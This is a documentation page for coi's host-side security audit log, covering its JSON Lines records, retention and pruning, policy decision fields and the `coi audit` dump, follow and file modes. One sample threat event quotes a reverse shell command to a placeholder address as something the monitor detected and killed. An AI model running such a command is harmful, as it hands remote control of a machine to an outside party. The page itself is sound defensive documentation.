# Audit Log

Coi records its policy decisions and security events to a structured, host-side audit log (JSON Lines), and exposes them with the `coi audit` command. The log is the forensic record of what coi decided when it set up the container and what the security monitor saw during a session — it lives on the host, persists after the container is gone (whole day files older than `[monitoring] audit_log_retention_days` are deleted; `0` keeps everything, pruning off; see [Retention and Pruning](#retention-and-pruning)), and is queryable with standard tools (`jq`, `grep`).

For the detection engine that produces the threat events (threat levels, automated pause/kill, nftables monitoring), see [Security Monitoring](Security-Monitoring).

## On-Disk Audit Logs

Threat events from the security monitor are logged to one file per UTC day, `~/.coi/audit/<container-name>.<YYYY-MM-DD>.jsonl`:

```json
{"id":"6f3f9db2-4c7a-4a1e-9b8e-2d1c0a5e7f41","timestamp":"2026-02-18T10:23:45.123456789Z","level":"critical","category":"process","title":"Reverse shell detected","description":"Process 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' (PID 4321) matches reverse shell pattern 'bash -i'","evidence":{"process":{"pid":4321,"command":"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1","user":"1000","pattern":"bash -i","indicators":["interactive bash"]}},"action":"killed"}
{"id":"2c8e1a44-0d5b-4f7c-a3e9-8b6f2d190c57","timestamp":"2026-02-18T10:24:01.005432100Z","level":"high","category":"filesystem","title":"Large workspace write detected","description":"Write 100.00 MB at 50.00 MB/sec (threshold: 50.00 MB)","evidence":{"file_write":{"write_bytes_mb":100,"write_rate_mb_per_sec":50,"threshold_mb":50,"duration":"current interval"}},"action":"paused"}
{"id":"9b1d7e02-5a3c-4c8f-b6d4-0e2a8c471f36","timestamp":"2026-02-18T10:25:30.892017400Z","level":"high","category":"network","title":"Unexpected network connection","description":"Connection to 192.168.1.100:22: Private address (should be blocked by firewall)","evidence":{"network":{"connection":{"protocol":"tcp","local_addr":"10.47.62.5:51234","remote_addr":"192.168.1.100:22","state":"ESTABLISHED","suspicious":true,"suspect_reason":"Private address (should be blocked by firewall)"},"reason":"Private address (should be blocked by firewall)","remote_host":"192.168.1.100"}},"action":"alerted"}
```

The nftables monitor logs separately to `~/.coi/audit/<container-name>-nft.<YYYY-MM-DD>.jsonl`. It records only the connections it flags as threats, not every connection.

A container can also have a legacy single-file log: `~/.coi/audit/<container-name>.jsonl` (and `<container-name>-nft.jsonl`). coi does not write to such a file, but it stays readable: `coi audit` prints it before the day files and `coi clean` prunes its aged entries.

Besides threat events, the day files also contain [policy decision records](#policy-decision-records) and one monitoring snapshot per poll interval (`timestamp`, `container`, `network`, `processes`, `filesystem`, `resources`, `threats`). Snapshots embed the threats detected in that poll, so a plain `grep` on `"level"` matches them too. To select only threat events:

```bash
coi audit <container-name> | jq -c 'select(.id != null and .category != "policy")'
```

### Retention and Pruning

`[monitoring] audit_log_retention_days` sets how long entries stay in the logs: a day file is deleted once its whole day is older than N days, so an entry can live up to one day past the retention. `0` keeps everything (pruning off). Unset inherits the default; the shipped default profile sets `30`.

Each monitor daemon (security and nftables) prunes its own log (`<container-name>` and `<container-name>-nft`) when it starts, then every 24 hours while it runs. Pruning runs in the background and does not delay monitoring. A prune deletes the aged day files and never the day file the daemon is writing to. A prune of a legacy single-file log rewrites the file without its aged head: entries are appended in time order, so the scan stops at the first entry inside the retention. An entry whose `timestamp` is missing or does not parse also stops the scan — pruning never deletes what it cannot date, and an entry after the stop is kept even if aged.

While it runs, a daemon holds an advisory `flock` on a sidecar file `~/.coi/audit/.<log>.lock` (e.g. `.<container-name>.jsonl.lock`) for its whole life. The lock lives on a sidecar because a legacy-log prune replaces that file by rename. A monitor start that finds the lock held waits: after 2 seconds it prints `[security] Waiting for audit log <path>: another coi process holds it (coi clean pruning it, or another monitor)...` to stderr; after 5 minutes it gives up with an error.

A `coi clean` run prunes every log in `~/.coi/audit` with the same retention as part of cleaning stopped containers (see [Clean Up](Container-Operations#clean-up)). It skips a log whose lock is held (`~/.coi/audit` holds every project's logs), a log whose container's session supervisor lock (`~/.coi/run/<container>.supervisor.lock`) is held, and a legacy log written in the last 10 minutes (a `-nft` log: the last 7 days); [Clean Up](Container-Operations#clean-up) lists every skip. A prune of a legacy log that is killed leaves a temp file `.<log>.prune-*`; while pruning is on, the next prune or `coi clean` deletes those older than 1 hour (a dry run sweeps nothing).

### Policy Decision Records

When coi sets up a container, it writes one record per policy decision to the container's audit day file `~/.coi/audit/<container-name>.<YYYY-MM-DD>.jsonl`, also when security monitoring is off. `coi shell` and `coi run` record every point in the table below; `coi container launch` and `coi container start` record the network policy they apply to a coi container.

```json
{"id":"3a7c9e15-2b4d-4f86-a0c1-7d5e8b2f9a63","timestamp":"2026-02-18T10:20:01.512345678Z","level":"info","category":"policy","title":"Network policy applied","description":"allowlist mode: only allowed_domains reachable","evidence":{"policy":{"point":"network_policy","resource":"allowlist","network":{"mode":"allowlist","allowed_domains":["api.anthropic.com","github.com"],"allow_local_network_access":false,"allow_host_access":false,"block_private_networks":true,"block_metadata_endpoint":true}}},"action":"applied"}
```

A policy record has the threat-event fields (see [Audit Log Field Reference](#audit-log-field-reference)) with `level` `info`, `category` `policy`, the reason in `description`, `action` `applied` or `refused`, and `evidence.policy`:

| `evidence.policy.point` | Recorded for | `action` | `resource` |
|-------|-------------|-------------|-------------|
| `trust_gate` | Each mount, socket, credential or port from an untrusted project config that coi drops because it is not approved with `coi trust` (see [Port Publishing](Port-Publishing#security-model)); each such mount that a reused persistent container still has from when it was created, until the container is recreated; each `allowed_domains` list from an untrusted project config that is not approved (see [Project Network Settings](Network-Isolation#project-network-settings)); no `allowed_domains` record is written in `none` mode, where coi drops the lists before the gate, or for a list a later trusted `allowed_domains` replaces | `refused` (dropped), `applied` (kept) | `<host path> -> <container path>`, the port, or the quoted `allowed_domains` entries |
| `untrusted_config` | Each setting refused from an untrusted project config or profile | `refused` | The setting, e.g. `network.mode=open` |
| `protected_path` | Each protected path coi mounts read-only or refuses to mount, also in a worktree's git common dir. A protected path a `secret_paths` mask covers has no device of its own; coi records it as `applied` unless it is a symlink or is absent (except an absent `.git/hooks` when `.git` is a dir). Outside a mask, coi records an absent path as `applied` only when it creates it. Which paths coi creates, skips or masks: see [Security Best Practices](Security-Best-Practices#how-it-works) | `applied` or `refused` | The path, relative to the workspace; a git common-dir path is absolute |
| `network_policy` | The network policy applied | `applied` | The network mode |

`evidence.policy.source` is the untrusted config file that set the resource (`trust_gate` and `untrusted_config`). `evidence.policy.network` (`network_policy` only) holds the policy the firewall rules enforce, not the raw config values: `mode`, `allowed_domains`, `allowed_ports`, `allow_local_network_access`, `allow_host_access`, `block_private_networks` and `block_metadata_endpoint`.

Monitor pause and kill records are threat events, not policy records. No policy record is written for a firewall verdict on a connection or for a write denied inside the container. A connection appears in `<container-name>-nft.<YYYY-MM-DD>.jsonl` only when the nftables monitor flags it.

### Audit Log Field Reference

Every JSONL threat event and policy record contains these fields:

| Field | Type | Description |
|-------|------|-------------|
| `id` | string | Unique event ID (UUID) |
| `timestamp` | string | RFC 3339 timestamp. Policy records are UTC; threat events and snapshots use the host's local time with its offset (a UTC host prints `Z`). A day file is named by the UTC day, so a local timestamp can show a different date than its file name |
| `level` | string | Level: `info`, `warning`, `high`, or `critical`; always `info` for policy records |
| `category` | string | Event category: `process`, `network`, `filesystem`, `environment`, `auth`, `proc_event`, or a sensitive-file category such as `credential_access` / `persistence`; `policy` for policy records |
| `title` | string | Short summary, e.g. `Reverse shell detected` |
| `description` | string | Detailed explanation (command, PID, byte counts, destination, ...) |
| `action` | string | Response taken: `logged`, `alerted`, `paused`, `killed`, `logged (already paused)`, or `deduplicated` (repeat of a recently alerted threat); `applied` or `refused` for policy records |
| `evidence` | object | Nested supporting data — exactly one sub-object is set per event |

Evidence sub-objects (typed per threat kind or policy record, serialized with `omitempty`):

| Evidence key | Emitted for | Example fields |
|-------|-------------|-------------|
| `evidence.process` | Suspicious processes and environment scanning | `pid`, `command`, `user` (numeric UID on the host), `pattern`, `indicators` |
| `evidence.network` | Unexpected network connections | `connection` (with `protocol`, `local_addr`, `remote_addr`, `state`), `reason`, `remote_host` |
| `evidence.filesystem` | Large workspace reads (large container I/O reads where coi cannot tell the workspace disk apart) | `read_bytes_mb`, `read_rate_mb_per_sec`, `threshold_mb`, `duration` (`current interval`, `<N> poll intervals`, or `sustained`) |
| `evidence.file_write` | Large workspace writes (large container I/O writes where coi cannot tell the workspace disk apart) | `write_bytes_mb`, `write_rate_mb_per_sec`, `threshold_mb`, `duration` (`current interval`, `<N> poll intervals`, or `sustained`) |
| `evidence.sensitive_file` | Sensitive-file access (fanotify) | `path`, `access`, `pid` |
| `evidence.process_count` | Fork-bomb / spawn-rate spikes | `count`, `threshold`, `delta` |
| `evidence.auth_log` | auth.log / syslog pattern matches | `log_file`, `line`, `pattern` |
| `evidence.proc_event` | Netlink PROC_EVENTS detections | `pid`, `command`, `pattern` |
| `evidence.disk_space` | The filesystem that holds `/tmp` over 80% full (WARNING) | `tmp_used_mb`, `tmp_total_mb`, `tmp_used_percent` |
| `evidence.policy` | Policy decision records | `point`, `resource`, `source`, `network` (see [Policy Decision Records](#policy-decision-records)) |

NFT network events (written to `<container-name>-nft.<YYYY-MM-DD>.jsonl`) use the same threat-event schema as above, with `evidence.network` populated: `connection.protocol`, `connection.local_addr` (container source IP:port), `connection.remote_addr` (destination IP:port), `reason` (e.g. `TCP connection to 1.2.3.4:4444`), and `remote_host`.

View audit logs:

```bash
# One snapshot of the container's monitoring state (auto-detects container from current workspace)
coi monitor

# Redraw the snapshot every 2 seconds until Ctrl+C (--watch 0, the default, is one-shot)
coi monitor --watch 2

# Or specify a container explicitly
coi monitor coi-abc123-1

# Specify workspace path for auto-detection
coi monitor --workspace /path/to/project

# Review historical events (the legacy file, then the day files, oldest first)
coi audit coi-abc123-1

# Filter by severity
coi audit coi-abc123-1 | grep '"level":"high"'
coi audit coi-abc123-1 | grep '"level":"critical"'
```

`coi monitor` and `coi audit` need the container to exist. Once it is deleted, read the files directly: `cat ~/.coi/audit/<container-name>.*.jsonl ~/.coi/audit/<container-name>-nft.*.jsonl` (the day files of the two logs, each oldest first), or one file with `coi audit --file <path>`.

In text output, `coi monitor` also lists, after the threats found in the current check, up to 10 threats the session's monitoring daemon logged for the container in the last 24 hours, newest first: time with date, level, title, category, description and, for a sensitive-file threat, the file and the process fields the record carries. A threat both current and logged is one row showing the action the daemon took. JSON output reports only the current-state rows, without these logged threats; `coi audit` prints the whole audit log.

`--watch` works only with text output: `--watch` with `--format json` (or `--json`) exits with code 2 and `--format json is not supported with --watch`.

## `coi audit` — Policy Decisions and Threat Events

`coi audit` exposes the audit stream as JSON Lines on stdout, ready to pipe into a SIEM, `jq`, or a flat file.

### Basic Usage

```bash
# Dump the host-side audit log for the container in the current workspace
coi audit

# Dump the host-side audit log for a specific container
coi audit coi-abc123-1

# Stream live events from the running container (in-container collector)
coi audit coi-abc123-1 --follow

# Re-stream a saved recording from a custom path
coi audit --file ./session.jsonl

# Print a file, then keep printing new lines as they are appended, until Ctrl+C
coi audit --file ./session.jsonl --follow
```

### Two Operating Modes

**Dump mode** (default, no `--follow`): reads the container's audit log — the legacy `~/.coi/audit/<container>.jsonl` if it exists, then its day files `~/.coi/audit/<container>.<YYYY-MM-DD>.jsonl`, oldest first — and prints it to stdout: the policy records coi wrote when it set up the container and, with monitoring enabled, the security monitoring daemon's threat events and snapshots. Use this to review historical events after a session ends. The container has to exist: for a `coi-...` container name Incus no longer lists, `coi audit` fails with `container '<name>' not found`; read the day files directly instead (`cat ~/.coi/audit/<container>.*.jsonl`, or `coi audit --file <path>` for one file). For an existing container without any of these files, `coi audit` fails with `no audit log found for container <name> (coi writes it when it sets up the container's session or network; use --follow for live in-container events)`. Ctrl+C or SIGTERM stops the print, and `coi audit` exits 0 as long as the command it is piped into is still running. If that command quits before the print is done (for example `coi audit ... | head -1` on a large log), `coi audit` ends with a non-zero status (141).

**Follow mode** (`--follow`): pushes a small POSIX-sh collector into the running container via `incus exec` and streams live events as they happen. No daemon is installed — the collector exits when `coi audit` is interrupted. Requires the container to be running.

**File mode** (`--file <path>`): reads exactly one JSONL file (a day file or the legacy single-file log) instead of the container's whole audit history, and overrides every other source, so no container is looked up. Without `--follow`, it prints the file once and stops on Ctrl+C or SIGTERM as dump mode does. With `--follow` (`-f`), it prints the file, then polls it every second for new lines until you press Ctrl+C or send SIGTERM, then exits 0; it does not start the in-container collector. When the file is a day file, the follow continues in the later day files of the same log: when the UTC day changes, coi waits for the next file if no record has been written yet; any other file is followed alone. When a prune of a legacy log replaces the file while `--follow` runs, it reopens the log when the inode at the path changes and resumes after the last line it printed, so it neither goes silent nor repeats lines.

### Event Format

Dump mode prints the host-side log's policy records, threat events and snapshots as-is (see [On-Disk Audit Logs](#on-disk-audit-logs)). Follow mode (and a replayed `--follow` recording) emits collector events as JSON Lines (one object per line), where the `type` field identifies the event source:

| `type` | Source | Key fields |
|--------|--------|------------|
| `exec` | `ps` diff every 2 s | `pid`, `ppid`, `comm`, `args` |
| `net` | `ss -tunp` diff every 5 s | `proto`, `state`, `local`, `peer`, `pid`, `comm` |
| `file` | auditd `PATH` and `CWD` records | `path`, `op` |
| `audit` | other auditd records / syslog / auth.log | `msg`, `raw` |
| `heartbeat` | Emitted every 10 s | `seq`, `sources` |

Every event also carries:

| Field | Description |
|-------|-------------|
| `ts` | ISO 8601 UTC timestamp with millisecond precision |
| `sessionId` | Container name (set by the host-side collector) |
| `container` | Container name |

Fields are sparse-populated with `omitempty` — only relevant fields appear for each event type.

**Example output:**

```jsonl
{"ts":"2026-05-05T14:30:11.123Z","sessionId":"coi-abc123-1","container":"coi-abc123-1","type":"exec","pid":1234,"ppid":1,"comm":"curl","args":"curl https://example.com"}
{"ts":"2026-05-05T14:30:12.005Z","sessionId":"coi-abc123-1","container":"coi-abc123-1","type":"net","proto":"tcp","state":"ESTAB","local":"10.47.62.5:54321","peer":"93.184.216.34:443","comm":"curl"}
{"ts":"2026-05-05T14:30:20.000Z","sessionId":"coi-abc123-1","container":"coi-abc123-1","type":"heartbeat","seq":1,"sources":"ss ps"}
```

### Event Sources (In Priority Order)

When `--follow` is active, the in-container collector tries sources in order:

1. **auditd** — tails `/var/log/audit/audit.log` if auditd is running; `PATH` and `CWD` records → `type=file`, all other records (such as `EXECVE` and `SYSCALL`) → `type=audit`
2. **syslog / auth.log** — fallback when auditd is absent; all lines become `type=audit` events
3. **`ss` snapshots** — `ss -tunp` every 5 s; only new connections (diff against previous snapshot) become `type=net` events
4. **`ps` snapshots** — `ps` every 2 s; only new PIDs (diff) become `type=exec` events
5. **heartbeat** — a `type=heartbeat` event every 10 s so the host can detect if the agent dies

The `sources` field of each heartbeat lists which sources are active (e.g. `"ss ps"` when auditd is absent).

### Heartbeat Liveness Detection

The host-side watcher monitors agent liveness:

- **Stale threshold**: 35 s (≈3 missed heartbeats + 5 s grace)
- When stale: a warning is printed to stderr and a synthetic `type=audit msg=agent.stale` event is injected into the stream so downstream consumers see it
- When recovered: an `msg=agent.alive` event is emitted

```text
[audit] WARNING agent silent on coi-abc123-1 for 36s (last heartbeat 2026-05-05T12:34:46Z)
[audit] agent recovered on coi-abc123-1 after 36s of silence
```

### Filtering and Piping

```bash
# Show only network connections
coi audit coi-abc123-1 --follow | jq -c 'select(.type=="net")'

# Show only new processes
coi audit coi-abc123-1 --follow | jq -c 'select(.type=="exec")'

# Save a full session recording
coi audit coi-abc123-1 --follow > ~/recordings/session-$(date +%Y%m%d).jsonl

# Replay a saved recording
coi audit --file ~/recordings/session-20260505.jsonl | jq '.type' | sort | uniq -c

# Count events by type from a live session
coi audit coi-abc123-1 --follow | jq -r '.type' | sort | uniq -c
```

### Tuning the In-Container Agent

The collector script reads these environment variables:

| Variable | Default | Effect |
|----------|---------|--------|
| `COI_AUDIT_NET_INTERVAL` | `5` | Seconds between `ss` snapshots |
| `COI_AUDIT_PROC_INTERVAL` | `2` | Seconds between `ps` snapshots |
| `COI_AUDIT_HEARTBEAT_INTERVAL` | `10` | Seconds between heartbeat events |

The collector runs inside the container (it is launched via `incus exec`, which does not forward the host environment), so setting these variables on the host before running `coi audit` has no effect. They must be present in the container's exec environment, e.g. via Incus instance config:

```bash
# Higher-resolution process tracking (1 s intervals)
# (add --project <name> if you changed [incus] project from its "default")
incus config set coi-abc123-1 environment.COI_AUDIT_PROC_INTERVAL=1
coi audit coi-abc123-1 --follow
```

Coi's own env plumbing (`[defaults] environment` / `forward_env`) applies to the AI-tool session it launches, not to the separate `incus exec` that runs the audit collector.

### Resource Overhead

The in-container collector has negligible overhead: ~4.5 MB RSS and ~0.0% CPU when idle. No eBPF, no daemon install, no new Go dependencies. The collector only runs while `coi audit --follow` is active and terminates immediately on Ctrl+C.

## See Also

- [Security Monitoring](Security-Monitoring) — the detection engine that produces these events (threat levels, automated response, nftables monitoring)
- [Session Logs](Session-Logs) — Coi's own operational logs (`coi logs`), distinct from security audit events
- [Architecture and Security Model](Architecture-and-Security-Model) — where audit logging fits in the defense layers
